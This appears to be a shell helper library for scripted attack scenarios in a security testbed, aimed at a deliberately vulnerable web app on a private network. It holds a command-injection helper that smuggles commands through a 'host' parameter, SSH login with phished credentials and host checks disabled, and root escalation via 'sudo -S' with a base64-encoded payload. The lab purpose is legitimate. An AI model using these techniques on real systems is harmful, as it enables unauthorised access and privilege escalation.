# Shared helpers for the attack scenarios. Each scenario runs from the
# attacker container and reaches the target only over the testbed network, the
# way a real intruder would: through the vulnerable web app or over SSH.
TARGET=${TARGET:-172.30.0.10}
WEB=${WEB:-http://$TARGET:8000}

say()  { printf '\n\033[1;36m== %s\033[0m\n' "$*"; }
step() { printf '\033[0;33m$ %s\033[0m\n' "$*"; }
note() { printf '   %s\n' "$*"; }

# Run a command on the target as www-data by abusing the command-injection
# bug in the "network diagnostics" page (CWE-78). This is the attacker's
# initial foothold; everything else builds on it.
web_exec() {
  curl -s --get "$WEB/lookup" --data-urlencode "host=localhost; $1" >/dev/null
}

DEPLOY_PASS=${DEPLOY_PASS:-'Deploy#2026'}

# Run a command over SSH using credentials the attacker has phished/guessed.
ssh_exec() {
  user=$1; pass=$2; shift 2
  sshpass -p "$pass" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
    -o LogLevel=ERROR "$user@$TARGET" "$@"
}

# Run a command as root: log in as deploy, escalate with `sudo -S` using the
# phished password. The payload is base64-encoded to survive the two shells
# it passes through, which keeps the scenarios readable.
root_exec() {
  enc=$(printf '%s' "$1" | base64 | tr -d '\n')
  ssh_exec deploy "$DEPLOY_PASS" "echo '$DEPLOY_PASS' | sudo -S -p '' sh -c \"echo $enc | base64 -d | sh\"" 2>/dev/null
}

pause() { sleep "${PACE:-6}"; }
